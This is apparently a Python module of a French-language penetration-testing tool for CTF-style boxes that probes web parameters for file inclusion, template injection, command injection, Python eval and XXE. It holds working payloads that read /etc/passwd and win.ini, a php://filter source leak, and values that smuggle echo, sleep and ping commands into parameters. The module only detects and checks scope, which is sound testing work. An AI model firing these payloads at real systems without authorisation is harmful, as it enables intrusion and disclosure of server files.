"""
Tests web guidés (« chocoscan webprobe ») : sur les paramètres trouvés, est-ce que ça réagit ?

Celles qui ouvrent le plus souvent une box sans CVE :

  lfi    le paramètre lit-il un fichier du serveur ? (/etc/passwd, win.ini, code source PHP)
  ssti   un calcul glissé dans un template est-il effectué ?
  cmd    un calcul glissé dans une commande système est-il effectué ? (en option : « sleep »)
  xxe    le paramètre transporte du XML (brut ou en base64) : une entité externe lit-elle un
         fichier du serveur ? (ex. BountyHunter : un rapport de bug encodé en base64)

C'est de la détection seulement : on lit un fichier public du système ou on fait calculer une
multiplication. Rien n'est écrit sur la cible et aucun shell n'est ouvert. L'exploitation reste
à faire à la main, dans le Repeater, avec la requête qui a réagi.

Comme pour « chocoscan leads » : tout reste dans le scope, GET par défaut. Le POST ne part que
si tu donnes toi-même le corps (--data) d'une page (--page).
"""

from __future__ import annotations

import base64
import json
import re
import secrets
import time
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from chocoscan.manualtests import send
from chocoscan.webtools import MAX_BODY, in_scope, load_workspace, opener, say

PARAM_RE = re.compile(r"[\w.\[\]-]{1,60}")
# Fichiers statiques : leurs « ?v=3 » ne mènent à rien
STATIC_EXT = (".js", ".mjs", ".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".woff", ".woff2", ".map")
URL_SOURCES = ("urls", "arjun", "ffuf", "gobuster", "feroxbuster", "nikto", "manuel", "js")
TESTS = ("lfi", "ssti", "cmd", "pyeval", "xxe")

XXE_FILES = [
    ("/etc/passwd", r"root:[^:\n]*:0:0:"),
    ("C:/Windows/win.ini", r"(?i)\[fonts\]|for 16-bit app support"),
]
_XML_ROOT = re.compile(r"<\s*([A-Za-z][\w:.-]*)")

LFI = [
    ("../../../../../../../../etc/passwd", r"root:[^:\n]*:0:0:"),
    ("....//....//....//....//....//....//....//etc/passwd", r"root:[^:\n]*:0:0:"),
    ("/etc/passwd", r"root:[^:\n]*:0:0:"),
    ("..\\..\\..\\..\\..\\..\\..\\windows\\win.ini", r"(?i)\[fonts\]|for 16-bit app support"),
]
PHP_SOURCE = "php://filter/convert.base64-encode/resource="
SSTI = ["{{%s*%s}}", "${%s*%s}", "<%%= %s*%s %%>", "#{%s*%s}", "*{%s*%s}"]
SLEEP = 5


def _set(pairs: list[tuple[str, str]], name: str, value: str) -> str:
    return urlencode([(k, value if k == name else v) for k, v in pairs])


def _xml_or_b64(value: str) -> tuple[str, bool]:
    """Contenu XML de `value` (brut, ou décodé en base64 comme BountyHunter) ; ("", False) sinon."""
    stripped = value.strip()
    if stripped.startswith("<"):
        return value, False
    try:
        raw = base64.b64decode(stripped + "=" * (-len(stripped) % 4), validate=True).decode("utf-8", "replace")
    except (ValueError, UnicodeDecodeError):
        return "", False
    return (raw, True) if raw.strip().startswith("<") else ("", False)


class Target:
    """Une requête et un de ses paramètres."""

    def __init__(self, url: str, name: str, data: str = ""):
        self.url, self.name, self.data = url, name, data
        self.method = "POST" if data else "GET"
        p = urlsplit(url)
        self.pairs = parse_qsl(data if data else p.query, keep_blank_values=True)
        self.original = next((v for k, v in self.pairs if k == name), "")

    def request(self, value: str) -> tuple[str, str]:
        """(url, corps) avec `value` dans le paramètre testé."""
        if self.data:
            return self.url, _set(self.pairs, self.name, value)
        p = urlsplit(self.url)
        return urlunsplit((p.scheme, p.netloc, p.path, _set(self.pairs, self.name, value), "")), ""

    def label(self) -> str:
        p = urlsplit(self.url)
        return f"{self.name} sur {p.netloc}{p.path or '/'}" + (" (POST)" if self.data else "")


def probe_targets(state, endpoints: list[str], limit: int, page: str = "", data: str = "") -> list[Target]:
    """
    Les paramètres à tester. Avec `page`, seulement les siens (et ceux de `data` en POST).
    Sinon : toutes les URLs à paramètres connues, plus ceux trouvés par Arjun.
    """
    if page:
        body = dict(parse_qsl(data, keep_blank_values=True))
        names = body if data else dict(parse_qsl(urlsplit(page).query, keep_blank_values=True))
        return [Target(page, n, data) for n in names if PARAM_RE.fullmatch(n)][:limit]

    urls: list[tuple[str, list[str]]] = []
    for f in state.findings:
        if f.source in URL_SOURCES and f.url:
            extra = [x.strip() for x in f.title.split(":", 1)[-1].split(",")] if f.source == "arjun" else []
            urls.append((f.url, extra))
    urls += [(u, []) for u in [*state.urls, *endpoints]]

    seen, out = set(), []
    for url, extra in urls:
        p = urlsplit(url)
        if p.scheme not in ("http", "https") or p.path.lower().endswith(STATIC_EXT) or not in_scope(url, state):
            continue
        present = [k for k, _ in parse_qsl(p.query, keep_blank_values=True)]
        for name in [*present, *extra]:
            key = (p.netloc, p.path, name.lower())
            if key in seen or not PARAM_RE.fullmatch(name):
                continue
            seen.add(key)
            full = url if name in present else urlunsplit(
                (p.scheme, p.netloc, p.path, (p.query + "&" if p.query else "") + urlencode({name: "x"}), ""))
            out.append(Target(full, name))
            if len(out) >= limit:
                return out
    return out


class Prober:
    def __init__(self, op, delay: float = 0.0, blind: bool = False):
        self.op, self.delay, self.blind = op, delay, blind
        self.sent = 0
        self.error = ""

    def fetch(self, t: Target, value: str) -> dict:
        if self.sent and self.delay:
            time.sleep(self.delay)
        self.sent += 1
        url, body = t.request(value)
        start = time.monotonic()
        r = send(self.op, t.method, url, body=body, timeout=15)
        text = r["body"][:MAX_BODY].decode("utf-8", "replace")
        if r.get("error"):
            self.error = r["error"]
        return {"url": url, "data": body, "status": r["status"], "text": text,
                "time": time.monotonic() - start}

    def hit(self, t: Target, test: str, payload: str, r: dict, evidence: str) -> dict:
        return {"test": test, "param": t.name, "method": t.method, "url": r["url"], "data": r["data"],
                "payload": payload, "evidence": evidence[:160], "status": r["status"]}

    def lfi(self, t: Target, baseline: str) -> dict | None:
        for payload, proof in LFI:
            if re.search(proof, baseline):
                continue                                    # déjà dans la page : ne prouve rien
            r = self.fetch(t, payload)
            m = re.search(proof, r["text"])
            if m:
                return self.hit(t, "lfi", payload, r, m.group(0))
        # Code source PHP : la réponse contient alors le fichier encodé en base64
        name = urlsplit(t.url).path.rsplit("/", 1)[-1]
        for resource in dict.fromkeys([name, "index", "index.php"]):
            if not resource:
                continue
            payload = PHP_SOURCE + resource
            r = self.fetch(t, payload)
            for chunk in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", r["text"]):
                if chunk in baseline:
                    continue
                try:
                    source = base64.b64decode(chunk + "=" * (-len(chunk) % 4)).decode("utf-8", "replace")
                except ValueError:
                    continue
                if "<?php" in source or "<?=" in source:
                    return self.hit(t, "lfi", payload, r, "code source PHP en base64")
        return None

    def ssti(self, t: Target, baseline: str) -> dict | None:
        a, b = 1000 + secrets.randbelow(9000), 1000 + secrets.randbelow(9000)
        product = a * b
        for template in SSTI:
            payload = template % (a, b)
            r = self.fetch(t, payload)
            # Certains moteurs écrivent 12,345,678
            for shown in (str(product), f"{product:,}"):
                if shown in r["text"] and shown not in baseline:
                    return self.hit(t, "ssti", payload, r, f"{a}*{b} = {shown}")
        return None

    def cmd(self, t: Target, baseline: str) -> dict | None:
        a, b = 1000 + secrets.randbelow(9000), 1000 + secrets.randbelow(9000)
        o, product = t.original, a * b
        echo, echo_ifs = f"echo chc$(({a}*{b}))", f"echo${{IFS}}chc$(({a}*{b}))"
        for payload, proof in ((f"{o};{echo}", f"chc{product}"), (f"{o}|{echo}", f"chc{product}"),
                               (f"{o}\n{echo}", f"chc{product}"), (f"{o}$({echo})", f"chc{product}"),
                               # variantes sans espace (filtre qui bloque juste " ") : ${IFS} les remplace
                               (f"{o};{echo_ifs}", f"chc{product}"), (f"{o}|{echo_ifs}", f"chc{product}"),
                               (f"{o}&set /a {a}*{b}", str(product))):       # Windows
            r = self.fetch(t, payload)
            if proof in r["text"] and proof not in baseline:
                return self.hit(t, "cmd", payload, r, f"{a}*{b} calculé par le serveur")
        if not self.blind:
            return None
        usual = self.fetch(t, o)["time"]
        for payload in (f"{o};sleep {SLEEP}", f"{o}|sleep {SLEEP}", f"{o}$(sleep {SLEEP})",
                        f"{o};sleep${{IFS}}{SLEEP}", f"{o}&ping -n {SLEEP + 1} 127.0.0.1"):
            r = self.fetch(t, payload)
            # Deux fois de suite : une page lente par hasard ne suffit pas
            if r["time"] >= usual + SLEEP - 1 and self.fetch(t, payload)["time"] >= usual + SLEEP - 1:
                return self.hit(t, "cmd", payload, r, f"réponse retardée de {r['time'] - usual:.0f} s (aveugle)")
        return None

    def pyeval(self, t: Target, baseline: str) -> dict | None:
        """Le paramètre va directement dans un eval()/exec() Python (pas de moteur de template,
        pas de commande système) : un calcul sans aucun délimiteur suffit (ex. Searchor, Busqueda).
        Pas de valeur réutilisée telle quelle dans le payload : un simple reflet ne doit pas suffire."""
        a, b = 1000 + secrets.randbelow(9000), 1000 + secrets.randbelow(9000)
        product = a * b
        payload = f"{a}*{b}"
        r = self.fetch(t, payload)
        for shown in (str(product), f"{product:,}"):
            if shown in r["text"] and shown not in baseline and payload not in r["text"]:
                return self.hit(t, "pyeval", payload, r, f"{a}*{b} = {shown}")
        return None

    def xxe(self, t: Target, baseline: str) -> dict | None:
        content, via_b64 = _xml_or_b64(t.original)
        if not content:
            return None
        m = _XML_ROOT.search(content)
        root = m.group(1) if m else "r"
        for path, proof in XXE_FILES:
            if re.search(proof, baseline):
                continue                                    # déjà dans la page : ne prouve rien
            payload_xml = (f'<?xml version="1.0"?><!DOCTYPE {root} '
                          f'[<!ENTITY xxe SYSTEM "file://{path}">]><{root}>&xxe;</{root}>')
            payload = base64.b64encode(payload_xml.encode()).decode() if via_b64 else payload_xml
            r = self.fetch(t, payload)
            m2 = re.search(proof, r["text"])
            if m2:
                return self.hit(t, "xxe", payload, r, m2.group(0))
        return None

    def run(self, t: Target, tests=TESTS) -> list[dict]:
        self.error = ""
        base = self.fetch(t, t.original)
        if not base["status"]:
            return []
        return [hit for test in tests if (hit := getattr(self, test)(t, base["text"]))]


def cmd_webprobe(args) -> None:
    ws, state = load_workspace(args.dir)
    op = opener(args.header or "", insecure=args.insecure, state=state, delay=args.delay)
    page = (args.page or "").strip()
    if args.data and not page:
        raise SystemExit("Avec un corps POST, indique aussi la page (URL)")
    if page and not in_scope(page, state):
        raise SystemExit(f"Hors scope : {page}")
    targets = probe_targets(state, ws.endpoints(), args.max, page, args.data or "")
    if not targets:
        say("Aucun paramètre à tester. Colle une URL avec ses paramètres dans « page » "
            "(ex. http://box.htb/index.php?page=about), ou lance d'abord katana ou Arjun.")
    tests = [x for x in args.tests.split(",") if x in TESTS] or list(TESTS)
    say(f"{len(targets)} paramètre(s), tests : {', '.join(tests)}" + (" + aveugle" if args.blind else ""))
    prober = Prober(op, args.delay, args.blind)
    found = 0
    with open(args.out, "w", encoding="utf-8") as out:
        for i, t in enumerate(targets, 1):
            hits = prober.run(t, tests)
            for h in hits:
                out.write(json.dumps(h, ensure_ascii=False) + "\n")
                out.flush()
            found += len(hits)
            if hits:
                for h in hits:
                    say(f"[{i}/{len(targets)}] !! {h['test']} : {t.label()} · {h['evidence']}")
            else:
                say(f"[{i}/{len(targets)}]    {t.label()} : "
                    + (f"✗ {prober.error}" if prober.error else "rien"))
    say(f"Terminé : {found} réaction(s) à reprendre dans le Repeater")


def add_parsers(sub) -> None:
    p = sub.add_parser("webprobe", help="Tests web guidés : LFI, injection de template et de commandes")
    p.add_argument("--dir", required=True)
    p.add_argument("-o", "--out", required=True)
    p.add_argument("-H", "--header", default="")
    p.add_argument("--page", default="", help="une URL précise (vide : tous les paramètres connus)")
    p.add_argument("--data", default="", help="corps POST de cette page (a=1&b=2)")
    p.add_argument("--tests", default=",".join(TESTS))
    p.add_argument("--blind", action="store_true", help="injection de commandes en aveugle (sleep)")
    p.add_argument("--delay", type=float, default=0.0)
    p.add_argument("--max", type=int, default=50)
    p.add_argument("-k", "--insecure", action="store_true")
    p.set_defaults(func=cmd_webprobe)
